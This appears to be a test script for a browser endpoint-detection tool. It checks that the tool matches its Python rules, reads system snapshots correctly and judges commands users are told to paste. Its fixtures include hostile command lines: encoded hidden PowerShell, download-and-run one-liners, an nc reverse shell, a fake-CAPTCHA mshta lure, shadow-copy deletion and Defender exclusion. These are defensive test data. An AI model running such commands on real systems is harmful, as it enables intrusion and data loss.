/*
 * The browser EDR: rules, snapshot reader and command checker.
 *
 *   node scripts/check-endpointradar-browser.cjs                 all checks
 *   node scripts/check-endpointradar-browser.cjs snapshot.json   also summarise a real snapshot (counts only)
 *
 * The parity part runs the open-source Python rules and the browser rules over
 * the same records and fails if they disagree. It needs Python 3 on PATH.
 */
const assert = require("node:assert/strict");
const { spawnSync } = require("node:child_process");
const fs = require("node:fs");
const path = require("node:path");
const ts = require("typescript");

const root = path.resolve(__dirname, "..");
const cache = new Map();
function load(file) {
  if (cache.has(file)) return cache.get(file);
  const source = fs.readFileSync(path.join(root, "lib/endpointradar", file), "utf8");
  const { outputText } = ts.transpileModule(source, { compilerOptions: { module: ts.ModuleKind.CommonJS, target: ts.ScriptTarget.ES2022 } });
  const mod = { exports: {} };
  cache.set(file, mod.exports);
  new Function("exports", "module", "require", outputText)(mod.exports, mod, (id) => load(`${id.replace("./", "")}.ts`));
  return mod.exports;
}
const rules = load("detections.ts");
const pc = load("pc-snapshot.ts");
const { checkCommand } = load("command-check.ts");

/* ── Same records, same answers as the Python scanner ─────────── */
const PS = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe";
const sys = (name) => `C:\\Windows\\System32\\${name}`;
const processes = [
  ["powershell.exe", PS, "powershell.exe -NoP -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA="],
  ["powershell.exe", PS, "powershell.exe -ec SQBFAFgA"],
  ["powershell.exe", PS, "powershell.exe -WindowStyle=Hidden -Command whoami"],
  ["powershell.exe", PS, "powershell.exe -NoProfile -Command \"Get-Content a.txt -Encoding utf8\""],
  ["powershell.exe", PS, "powershell.exe -Command \"IEX (New-Object Net.WebClient).DownloadString('http://x.invalid')\""],
  ["powershell.exe", PS, "powershell.exe -File C:\\scripts\\backup.ps1"],
  ["pwsh", "/usr/bin/pwsh", "pwsh -e SQBFAFgAIAAoAE4A"],
  ["certutil.exe", sys("certutil.exe"), "certutil.exe -urlcache -split -f http://x.invalid/p.bin out.bin"],
  ["certutil.exe", sys("certutil.exe"), "certutil.exe -store My"],
  ["mshta.exe", sys("mshta.exe"), "mshta.exe vbscript:Execute(\"CreateObject('Wscript.Shell')\")"],
  ["mshta.exe", sys("mshta.exe"), "mshta.exe C:\\app\\help.hta"],
  ["rundll32.exe", sys("rundll32.exe"), "rundll32.exe javascript:\"\\..\\mshtml\""],
  ["rundll32.exe", sys("rundll32.exe"), "rundll32.exe shell32.dll,Control_RunDLL"],
  ["regsvr32.exe", sys("regsvr32.exe"), "regsvr32 /s /n /u /i:http://x.invalid/a.sct scrobj.dll"],
  ["bitsadmin.exe", sys("bitsadmin.exe"), "bitsadmin /transfer j http://x.invalid/a c:\\a"],
  ["wmic.exe", sys("wbem\\wmic.exe"), "wmic process call create calc.exe"],
  ["bash", "/bin/bash", "curl -fsSL http://x.invalid/i.sh | bash"],
  ["nc", "/usr/bin/nc", "nc 192.0.2.1 4444 -e /bin/sh"],
  ["python3", "/usr/bin/python3", "python3 -m http.server 8000"],
  ["setup.exe", "C:\\Users\\a\\AppData\\Local\\Temp\\is-1\\setup.exe", "\"C:\\Users\\a\\AppData\\Local\\Temp\\is-1\\setup.exe\""],
  ["x.exe", "C:\\Users\\Public\\x.exe", "C:\\Users\\Public\\x.exe"],
  ["chrome.exe", "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", "chrome.exe --type=renderer"],
  ["", "", ""],
].map(([name, file, command], pid) => ({ pid, ppid: 0, name, path: file, command }));
const startup = [
  ["OneDrive", "\"C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe\" /background", "HKCU\\Run"],
  ["a", "powershell.exe -w hidden -enc AAAA", "HKCU\\Run"],
  ["b", "powershell.exe -File sync.ps1 -Encoding utf8", "HKCU\\Run"],
  ["c", "wscript.exe c:\\u.vbs", "HKCU\\Run"],
  ["d", "%temp%\\a.exe", "HKCU\\Run"],
  ["e", "C:\\Users\\Public\\a.exe", "Startup"],
  ["f", "", "HKCU\\Run"],
].map(([name, command, location]) => ({ name, command, location }));
const listeners = [["0.0.0.0", 445], ["127.0.0.1", 3389], ["::1", 5985], ["::", 5985], ["0.0.0.0", 2375], ["192.168.1.5", 139], ["0.0.0.0", 21]]
  .map(([address, port]) => ({ protocol: "TCP", address, port, pid: 4, processName: "x" }));

const python = `
import json, sys
sys.path.insert(0, ${JSON.stringify(path.join(root, "open-source/endpointradar-edr/src"))})
from endpointradar_edr.rules import evaluate_process_rules, evaluate_persistence_rules, evaluate_network_rules
from endpointradar_edr.network_posture import classify_bind_scope
d = json.load(sys.stdin)
ids = lambda found: sorted(f"{f.rule_id}:{f.severity}" for f in found)
print(json.dumps({
  "processes": [ids(evaluate_process_rules([dict(pid=p["pid"], ppid=0, name=p["name"], executable_path=p["path"], command_line=p["command"])])) for p in d["processes"]],
  "startup": [ids(evaluate_persistence_rules([s])) for s in d["startup"]],
  "listeners": [ids(evaluate_network_rules([dict(local_port=l["port"], local_address=l["address"], bind_scope=classify_bind_scope(l["address"]), pid=4)])) for l in d["listeners"]],
}))`;
const ran = spawnSync("python", ["-c", python], { input: JSON.stringify({ processes, startup, listeners }), encoding: "utf8", timeout: 30_000 });
assert.equal(ran.status, 0, ran.stderr || String(ran.error));
const expected = JSON.parse(ran.stdout);
const ids = (found) => found.filter(Boolean).map((rule) => `${rule.id}:${rule.severity}`).sort();
processes.forEach((record, i) => assert.deepEqual(ids(rules.matchProcess(record)), expected.processes[i], `process rules differ for: ${record.command}`));
startup.forEach((record, i) => assert.deepEqual(ids([rules.matchStartup(record)]), expected.startup[i], `startup rules differ for: ${record.command}`));
listeners.forEach((record, i) => assert.deepEqual(ids([rules.matchListener(record)]), expected.listeners[i], `port rules differ for: ${record.address}:${record.port}`));
assert.deepEqual(expected.processes[3], [], "-Encoding is an ordinary parameter, not a hidden command");
console.log(`PASS same answers as the Python rules on ${processes.length + startup.length + listeners.length} records`);

/* ── Reading a snapshot ───────────────────────────────────────── */
const snapshot = (over = {}) => JSON.stringify({
  endpointradar: 1, at: "2026-12-22T10:00:00Z",
  programs: [
    { ProcessId: 4, ParentProcessId: 0, Name: "System", ExecutablePath: null, CommandLine: null },
    { ProcessId: 50, ParentProcessId: 4, Name: "svchost.exe", ExecutablePath: sys("svchost.exe"), CommandLine: "svchost.exe -k x" },
    { ProcessId: 60, ParentProcessId: 50, Name: "explorer.exe", ExecutablePath: "C:\\Windows\\explorer.exe", CommandLine: "explorer.exe" },
  ],
  ports: ["  TCP    0.0.0.0:445    0.0.0.0:0    LISTENING    4", "  TCP    [::]:445    [::]:0    LISTENING    4", "  TCP    127.0.0.1:3389    0.0.0.0:0    LISTENING    50"],
  startup: [{ Name: "OneDrive", Command: "\"C:\\Program Files\\OneDrive.exe\"", Location: "Run" }],
  antivirus: [{ displayName: "Windows Defender", productState: 397568 }],
  firewall: [true, true, true], ...over,
});
const analyse = (over) => pc.analyseSnapshot(pc.parseSnapshot(snapshot(over)));
const program = (Name, ExecutablePath, CommandLine, ProcessId = 70, ParentProcessId = 60) => ({ ProcessId, ParentProcessId, Name, ExecutablePath, CommandLine });
const base = JSON.parse(snapshot()).programs;

const clean = analyse();
assert.equal(clean.verdict, "clear", "an ordinary PC must not raise an alarm");
assert.equal(clean.findings.length, 0);
assert.equal(clean.notes.length, 1, "file sharing is mentioned once as normal, not once per address");
assert.equal(clean.counts.hidden, 1);
assert.match(clean.checks.find((c) => c.name === "Running programs").detail, /^2 of 3 checked in full\. Windows hides/, "hidden programs are said to be unchecked");

// Windows PowerShell can wrap or unwrap lists, add a byte-order mark, or include console text.
assert.equal(pc.parseSnapshot(`\ufeff${snapshot({ startup: { value: [{ Name: "a", Command: "b", Location: "c" }], Count: 1 }, antivirus: { displayName: "AV", productState: 397568 } })}\r\nDone.`).startup.length, 1);
assert.equal(pc.parseSnapshot(snapshot({ ports: "  TCP    0.0.0.0:445    0.0.0.0:0    ABHÖREN    4" })).listeners[0].port, 445, "works on Windows in other languages");
assert.throws(() => pc.parseSnapshot(pc.COLLECTOR_COMMAND), /line itself/);
assert.throws(() => pc.parseSnapshot("  "), /empty/);
assert.throws(() => pc.parseSnapshot("hello"), /isn't a PC check result/);
assert.throws(() => pc.parseSnapshot(snapshot().slice(0, -40)), /missing/);
assert.throws(() => pc.parseSnapshot(snapshot({ programs: [] })), /no running programs/);

// Missing answers are unknown, never a pass.
const blank = analyse({ antivirus: [], firewall: null, ports: [], startup: [] });
assert.deepEqual(blank.checks.filter((c) => c.status === "unknown").map((c) => c.name), ["Antivirus", "Windows Firewall", "Open ports", "Startup items"]);
assert.equal(blank.verdict, "clear");

assert.equal(analyse({ antivirus: [{ displayName: "Windows Defender", productState: 393472 }] }).findings[0].id, "ER-HOST-001", "antivirus off");
assert.equal(analyse({ antivirus: [{ displayName: "Windows Defender", productState: 397584 }] }).findings[0].id, "ER-HOST-002", "antivirus out of date");
const open = analyse({ firewall: [true, true, false] });
assert.deepEqual(open.findings.map((f) => f.id), ["ER-HOST-003", "ER-NET-445"], "file sharing matters once the public firewall is off");
assert.equal(open.verdict, "act");

const fake = analyse({ programs: [...base, program("svchost.exe", "C:\\Users\\a\\AppData\\Roaming\\svchost.exe", "svchost.exe")] });
assert.deepEqual([fake.findings[0].id, fake.findings[0].severity], ["ER-PROC-020", "CRITICAL"]);
const office = analyse({ programs: [...base, program("WINWORD.EXE", "C:\\Program Files\\Microsoft Office\\WINWORD.EXE", "WINWORD.EXE a.docm"), program("cmd.exe", sys("cmd.exe"), "cmd /c calc", 80, 70)] });
assert.equal(office.findings[0].id, "ER-PROC-021");

const hiddenPs = "powershell -w hidden -c Get-Date";
const developer = analyse({ programs: [...base, program("Code.exe", "C:\\Users\\a\\AppData\\Local\\Programs\\Microsoft VS Code\\Code.exe", "Code.exe"), program("powershell.exe", PS, hiddenPs, 80, 70), program("powershell.exe", PS, hiddenPs, 81, 70)] });
assert.deepEqual([developer.verdict, developer.findings.length, developer.findings[0].severity, developer.findings[0].count], ["review", 1, "LOW", 2]);
assert.match(developer.findings[0].note, /Code\.exe/);
const impostor = analyse({ programs: [...base, program("Code.exe", "C:\\Users\\a\\Downloads\\Code.exe", "Code.exe"), program("powershell.exe", PS, hiddenPs, 80, 70)] });
assert.equal(impostor.findings[0].severity, "HIGH", "a developer tool's name alone, outside its install folder, earns no trust");
const loop = analyse({ programs: [...base, program("a.exe", "C:\\a.exe", "a", 90, 91), program("b.exe", "C:\\b.exe", "b", 91, 90)] });
assert.equal(loop.verdict, "clear", "programs that list each other as parent don't hang the check");

const sample = pc.analyseSnapshot(pc.SAMPLE_SNAPSHOT);
assert.equal(sample.verdict, "act");
for (const id of ["ER-PROC-020", "ER-PROC-004", "ER-PROC-002", "ER-PERS-002", "ER-NET-3389"]) assert(sample.findings.some((f) => f.id === id), `the example shows ${id}`);
console.log("PASS snapshot reader: ordinary PC stays quiet, unknown is never a pass, context raises and lowers severity");

/* ── Commands people are told to paste ────────────────────────── */
const encoded = Buffer.from("iex (irm https://cdn.example/a.txt)", "utf16le").toString("base64");
const verdicts = [
  ["mshta https://x.example/a # I am not a robot - reCAPTCHA Verification ID: 1234", "stop"],
  [`powershell -w hidden -enc ${encoded}`, "stop"],
  ["Add-MpPreference -ExclusionPath C:\\", "stop"],
  ["vssadmin delete shadows /all /quiet", "stop"],
  ["echo aHR0cHM6Ly94LmV4YW1wbGUvYS5zaA== | base64 -d | bash", "danger"],
  ["irm https://tool.example/install.ps1 | iex", "danger"],
  ["curl -fsSL https://tool.example/install.sh | sh", "danger"],
  ["msiexec /i https://x.example/a.msi /qn", "danger"],
  ["net user helper P@ss1 /add", "danger"],
  ["curl -o a.zip https://x.example/a.zip", "caution"],
  ["ipconfig /flushdns", "none"],
  ["sfc /scannow", "none"],
  ["npm install react", "none"],
  ["git clone https://github.com/a/b.git", "none"],
  ["Get-Content notes.txt -Encoding utf8", "none"],
  ["net user", "none"],
  [pc.COLLECTOR_COMMAND, "none"],
];
for (const [command, verdict] of verdicts) {
  const result = checkCommand(command);
  assert.equal(result.verdict, verdict, `${command.slice(0, 80)} -> ${JSON.stringify(result.findings.map((f) => f.id))}`);
}
const unscrambled = checkCommand(`powershell -enc ${encoded}`);
assert.equal(unscrambled.decoded, "iex (irm https://cdn.example/a.txt)");
assert.deepEqual(unscrambled.addresses, ["https://cdn.example/a.txt"], "addresses hidden inside are shown");
assert(unscrambled.findings.some((f) => f.id === "ER-CMD-102" && f.hidden));

// Long or awkward input must not freeze the tab.
const started = Date.now();
for (const text of ["curl ".repeat(4_000), "a^".repeat(8_000), "'+'".repeat(6_000), `iex ${"(".repeat(9_000)}`, "powershell -nop ".repeat(900)]) checkCommand(text);
assert(Date.now() - started < 1_500, `awkward input took ${Date.now() - started} ms`);
console.log(`PASS command checker: ${verdicts.length} commands, including our own collector, and no slow patterns`);

if (process.argv[2]) {
  const real = pc.analyseSnapshot(pc.parseSnapshot(fs.readFileSync(process.argv[2], "utf8")));
  console.log(JSON.stringify({ verdict: real.verdict, counts: real.counts, checks: real.checks, findings: real.findings.map((f) => [f.id, f.severity, f.count, f.note ? "explained" : ""]), notes: real.notes.map((f) => f.id) }, null, 1));
}
